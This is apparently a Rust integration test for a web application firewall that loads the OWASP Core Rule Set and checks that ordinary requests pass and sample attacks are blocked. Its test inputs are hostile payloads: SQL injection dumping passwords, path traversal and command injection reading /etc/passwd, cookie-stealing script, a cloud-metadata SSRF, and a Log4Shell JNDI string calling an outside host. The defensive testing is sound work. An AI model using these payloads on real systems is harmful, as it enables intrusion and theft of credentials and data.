//! How much of the pinned Core Rule Set the engine can run today.
//!
//! The figures are exact on purpose. They only move when the engine learns
//! something or forgets something, and either way the change has to be made
//! here by hand, where it is visible in review.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use mxwaf_engine::{Action, DataFile, Mode, Policy, Request, RuleSet, SourceFile, Waf};

fn corpus_dir() -> PathBuf {
    let dir = std::env::var_os("MXWAF_CRS_DIR").map_or_else(
        || Path::new(env!("CARGO_MANIFEST_DIR")).join("../../third_party/coreruleset"),
        PathBuf::from,
    );
    assert!(
        dir.join("rules").is_dir(),
        "Core Rule Set not found at {}; run scripts/fetch-crs.sh",
        dir.display()
    );
    dir
}

/// The files of `rules/` with this extension, as (name, content), sorted by name.
fn files(dir: &Path, extension: &str) -> Vec<(String, Vec<u8>)> {
    let mut found: Vec<(String, Vec<u8>)> = std::fs::read_dir(dir.join("rules"))
        .expect("read rules directory")
        .map(|entry| entry.expect("directory entry").path())
        .filter(|path| path.extension().is_some_and(|ext| ext == extension))
        .map(|path| {
            let name = path
                .file_name()
                .expect("file name")
                .to_string_lossy()
                .into_owned();
            (name, std::fs::read(&path).expect("read file"))
        })
        .collect();
    found.sort();
    found
}

#[test]
fn core_rule_set_loads_and_reports_what_cannot_run() {
    let dir = corpus_dir();
    // The order a deployment includes them in: the setup file, then the rules.
    let setup = std::fs::read(dir.join("crs-setup.conf.example")).expect("read setup file");
    let mut texts = vec![("crs-setup.conf.example".to_string(), setup)];
    texts.extend(files(&dir, "conf"));
    let texts: Vec<(String, String)> = texts
        .into_iter()
        .map(|(name, bytes)| (name, String::from_utf8(bytes).expect("rule file is UTF-8")))
        .collect();
    let sources: Vec<SourceFile> = texts
        .iter()
        .map(|(name, text)| SourceFile { name, text })
        .collect();
    let data_files = files(&dir, "data");
    let data: Vec<DataFile> = data_files
        .iter()
        .map(|(name, content)| DataFile { name, content })
        .collect();

    let rules = match RuleSet::compile(&sources, &data) {
        Ok(rules) => rules,
        Err(errors) => panic!(
            "{} load errors:\n{}",
            errors.len(),
            errors
                .iter()
                .map(ToString::to_string)
                .collect::<Vec<_>>()
                .join("\n")
        ),
    };
    let report = rules.report();

    // Every missing piece, with the number of rules that wait for it.
    let mut missing: BTreeMap<&str, usize> = BTreeMap::new();
    for rule in &report.unsupported {
        for reason in &rule.reasons {
            *missing.entry(reason).or_default() += 1;
        }
    }
    let mut by_count: Vec<(&str, usize)> = missing.into_iter().collect();
    by_count.sort_by(|a, b| b.1.cmp(&a.1).then(a.0.cmp(b.0)));
    println!(
        "executable {}, unsupported {}, ignored directives {}",
        rules.executable_rules().len(),
        report.unsupported.len(),
        report.ignored.len()
    );
    for (reason, count) in &by_count {
        println!("{count:5}  {reason}");
    }

    // No rule of the response or logging phases reads the request body: it
    // can be let go once the request is decided.
    assert!(
        !rules.reads_request_body_late(),
        "a late rule reads the body"
    );
    assert_eq!(rules.executable_rules().len(), 626, "executable rules");
    assert_eq!(report.unsupported.len(), 2, "unsupported rules");
    assert_eq!(report.ignored.len(), 0, "ignored directives");

    // The part of the rule set that already runs, exercised end to end
    // through the decision layer in block mode.
    let waf = Waf::new(rules);
    let policy = Policy {
        mode: Mode::Block,
        ..Policy::default()
    };
    let request = |method: &str, uri: &str, agent: &str| Request {
        method: method.as_bytes().to_vec(),
        uri: uri.as_bytes().to_vec(),
        protocol: b"HTTP/1.1".to_vec(),
        headers: vec![
            (b"Host".to_vec(), b"example.com".to_vec()),
            (b"User-Agent".to_vec(), agent.as_bytes().to_vec()),
            (b"Accept".to_vec(), b"*/*".to_vec()),
        ],
        ..Request::default()
    };
    let browser = "Mozilla/5.0 (X11; Linux x86_64) Firefox/130.0";
    let inspect = |method: &str, uri: &str, agent: &str| {
        let decision = waf.inspect(&request(method, uri, agent), &policy);
        let ids: Vec<u64> = decision
            .signals
            .iter()
            .filter(|signal| signal.layer == mxwaf_engine::Layer::Rules)
            .map(|signal| signal.id.parse().expect("rule id"))
            .collect();
        let semantic: Vec<&str> = decision
            .signals
            .iter()
            .filter(|signal| signal.layer == mxwaf_engine::Layer::Semantic)
            .map(|signal| signal.id.as_str())
            .collect();
        println!(
            "{method} {uri} [{agent}] -> {:?} {ids:?} {semantic:?}",
            decision.action
        );
        (decision.action, ids)
    };

    // Ordinary requests: nothing blocked, nothing even recorded.
    for uri in [
        "/",
        "/index.html?id=42",
        "/search?q=rust+web+application+firewall&page=2",
        "/api/v1/users/1234/orders?sort=-created_at&limit=20",
        "/static/css/site.min.css?v=3.1.4",
        "/blog/2026/10/how-to-select-a-database",
    ] {
        assert_eq!(
            inspect("GET", uri, browser),
            (Action::Allow, vec![]),
            "{uri}"
        );
        // Nor by the semantic layer.
        let all = waf.inspect(&request("GET", uri, browser), &policy);
        assert!(all.signals.is_empty(), "{uri}: {:?}", all.signals);
    }

    let blocked = Action::Block { status: 403 };
    // Each attack is blocked by the scoring rule, and the detection rule that
    // raised the score is named.
    let sqli = "/item?id=1%27%20UNION%20SELECT%20username,password%20FROM%20users--%20-";
    let attacks: [(&str, &str, &str, &[u64]); 9] = [
        (
            "TRACK",
            "/index.html?id=42",
            browser,
            &[911_100, 949_110, 980_170],
        ),
        (
            "GET",
            "/",
            "sqlmap/1.8.4#stable (https://sqlmap.org)",
            &[913_100, 949_110, 980_170],
        ),
        (
            "GET",
            "/download?file=../../../../etc/passwd",
            browser,
            &[930_100, 930_110, 930_120, 932_160, 949_110, 980_170],
        ),
        (
            "GET",
            sqli,
            browser,
            &[942_100, 942_190, 942_270, 942_360, 949_110, 980_170],
        ),
        (
            "GET",
            "/ping?host=127.0.0.1;cat%20/etc/passwd",
            browser,
            &[930_120, 932_160, 949_110, 980_170],
        ),
        (
            "GET",
            "/q?s=%3Cscript%3Ealert(document.cookie)%3C/script%3E",
            browser,
            &[
                941_100, 941_110, 941_160, 941_180, 941_390, 949_110, 980_170,
            ],
        ),
        (
            "GET",
            "/page?url=http://169.254.169.254/latest/meta-data/",
            browser,
            &[931_100, 934_110, 949_110, 980_170],
        ),
        (
            "GET",
            "/index.php?page=php://filter/convert.base64-encode/resource=index",
            browser,
            &[933_140, 949_110, 980_170],
        ),
        (
            "GET",
            "/?x=${jndi:ldap://203.0.113.5/a}",
            browser,
            &[932_130, 933_135, 944_150, 949_110, 980_170],
        ),
    ];
    // All of them are run before any is checked, so that one changed result
    // does not hide the others in the output.
    let results: Vec<_> = attacks
        .iter()
        .map(|&(method, uri, agent, expected)| (uri, inspect(method, uri, agent), expected))
        .collect();
    for (uri, got, expected) in results {
        assert_eq!(got, (blocked, expected.to_vec()), "{uri}");
    }
    // The semantic layer recognises the ones that are fragments of a
    // language it reads, independently of the rules.
    let semantic = |uri: &str| -> Vec<String> {
        waf.inspect(&request("GET", uri, browser), &policy)
            .signals
            .iter()
            .filter(|signal| signal.layer == mxwaf_engine::Layer::Semantic)
            .map(|signal| signal.id.clone())
            .collect()
    };
    for (uri, kind) in [
        (
            "/download?file=../../../../etc/passwd",
            "semantic-path-traversal",
        ),
        (sqli, "semantic-sqli"),
        (
            "/index.php?page=php://filter/convert.base64-encode/resource=index",
            "semantic-file-inclusion",
        ),
        (
            "/?x=${jndi:ldap://203.0.113.5/a}",
            "semantic-template-injection",
        ),
    ] {
        assert!(
            semantic(uri).iter().any(|id| id == kind),
            "{uri}: {:?}",
            semantic(uri)
        );
    }

    // Combining: with the score threshold out of reach the rules alone block
    // nothing, and the attacks the semantic layer reads are still blocked,
    // each naming the rule that agreed. Ordinary requests pass.
    let combining = Policy {
        mode: Mode::Block,
        semantic: mxwaf_engine::Semantic::Combine,
        variables: vec![(
            "inbound_anomaly_score_threshold".to_string(),
            b"10000".to_vec(),
        )],
        ..Policy::default()
    };
    for uri in [
        "/download?file=../../../../etc/passwd",
        sqli,
        "/index.php?page=php://filter/convert.base64-encode/resource=index",
        "/?x=${jndi:ldap://203.0.113.5/a}",
    ] {
        let decision = waf.inspect(&request("GET", uri, browser), &combining);
        assert!(
            matches!(decision.cause, Some(mxwaf_engine::Cause::Combined { .. })),
            "{uri}: {:?}",
            decision.cause
        );
    }
    for uri in ["/", "/search?q=rust+web+application+firewall&page=2"] {
        let decision = waf.inspect(&request("GET", uri, browser), &combining);
        assert_eq!(decision.action, Action::Allow, "{uri}");
    }

    // Per-route settings reach the rule set as variables, with no reload:
    // with the threshold raised to two critical findings, one is recorded
    // and let through, and two still block.
    let lenient = Policy {
        mode: Mode::Block,
        variables: vec![(
            "inbound_anomaly_score_threshold".to_string(),
            b"10".to_vec(),
        )],
        ..Policy::default()
    };
    let rule_ids = |decision: &mxwaf_engine::Decision| -> Vec<u64> {
        decision
            .signals
            .iter()
            .filter(|signal| signal.layer == mxwaf_engine::Layer::Rules)
            .filter_map(|signal| signal.id.parse().ok())
            .collect()
    };
    let one = waf.inspect(&request("TRACK", "/index.html?id=42", browser), &lenient);
    assert_eq!((one.action, rule_ids(&one)), (Action::Allow, vec![911_100]));
    let two = waf.inspect(&request("TRACK", "/", "sqlmap/1.8.4"), &lenient);
    assert_eq!(
        (two.action, rule_ids(&two)),
        (blocked, vec![911_100, 913_100, 949_110, 980_170])
    );

    // A higher paranoia level runs rules that the default level skips.
    let strict = Policy {
        mode: Mode::Block,
        variables: vec![("blocking_paranoia_level".to_string(), b"2".to_vec())],
        ..Policy::default()
    };
    let uri = "/?a=abc%0aDROP%20sampletable%3B--";
    let at_default = waf.inspect(&request("GET", uri, browser), &policy);
    let at_strict = waf.inspect(&request("GET", uri, browser), &strict);
    println!(
        "PL1 {:?} / PL2 {:?}",
        rule_ids(&at_default),
        rule_ids(&at_strict)
    );
    assert!(rule_ids(&at_strict).len() > rule_ids(&at_default).len());
    assert_eq!(at_strict.action, blocked);

    // A route can exclude a detection rule; the scoring rule then has nothing to add up.
    let excluding = Policy {
        mode: Mode::Block,
        excluded_rules: vec![(911_100, 911_100)],
        ..Policy::default()
    };
    let excluded = waf.inspect(&request("TRACK", "/index.html?id=42", browser), &excluding);
    assert_eq!(
        (excluded.action, rule_ids(&excluded)),
        (Action::Allow, vec![])
    );

    // Leaving out the rules that add up the score switches blocking off;
    // they deny nothing themselves, and it still has to show.
    let unscored = Policy {
        mode: Mode::Block,
        excluded_rules: vec![(949_052, 949_063), (949_152, 949_163)],
        ..Policy::default()
    };
    let unscored = waf.inspect(&request("GET", sqli, browser), &unscored);
    assert_eq!(unscored.action, Action::Allow);
    assert!(unscored
        .signals
        .iter()
        .any(|s| s.id == "control-rule-excluded"));

    // A site that accepts plain-text bodies: the rule set's own switch has
    // them read as forms, so an attack in one is found by the attack rules
    // and not merely by the engine refusing what it could not parse.
    let types = "|application/x-www-form-urlencoded| |application/json| |text/plain|";
    let plain_text = |forced: &str| Policy {
        mode: Mode::Block,
        variables: vec![
            (
                "allowed_request_content_type".to_string(),
                types.as_bytes().to_vec(),
            ),
            (
                "enforce_bodyproc_urlencoded".to_string(),
                forced.as_bytes().to_vec(),
            ),
        ],
        ..Policy::default()
    };
    let mut posted = request("POST", "/comment", browser);
    posted
        .headers
        .push((b"Content-Type".to_vec(), b"text/plain".to_vec()));
    posted
        .headers
        .push((b"Content-Length".to_vec(), b"52".to_vec()));
    posted.body = b"id=1' UNION SELECT username,password FROM users-- -".to_vec();
    let forced = waf.inspect(&posted, &plain_text("1"));
    println!("forced form: {:?}", rule_ids(&forced));
    assert_eq!(forced.action, blocked);
    assert!(rule_ids(&forced).contains(&942_100));
    assert!(forced.signals.iter().all(|s| s.id != "body-not-parsed"));
    // Without the switch the engine does not read it, and its bytes are scanned.
    let unforced = waf.inspect(&posted, &plain_text("0"));
    assert_eq!(unforced.action, blocked);
    assert!(!rule_ids(&unforced).contains(&942_100));
    assert!(unforced.signals.iter().any(|s| s.id == "body-not-parsed"));
    // An ordinary note in plain text goes through.
    posted.body = b"Thanks, see you on Monday at ten.".to_vec();
    let harmless = waf.inspect(&posted, &plain_text("1"));
    assert_eq!(
        (harmless.action, rule_ids(&harmless)),
        (Action::Allow, vec![])
    );
}
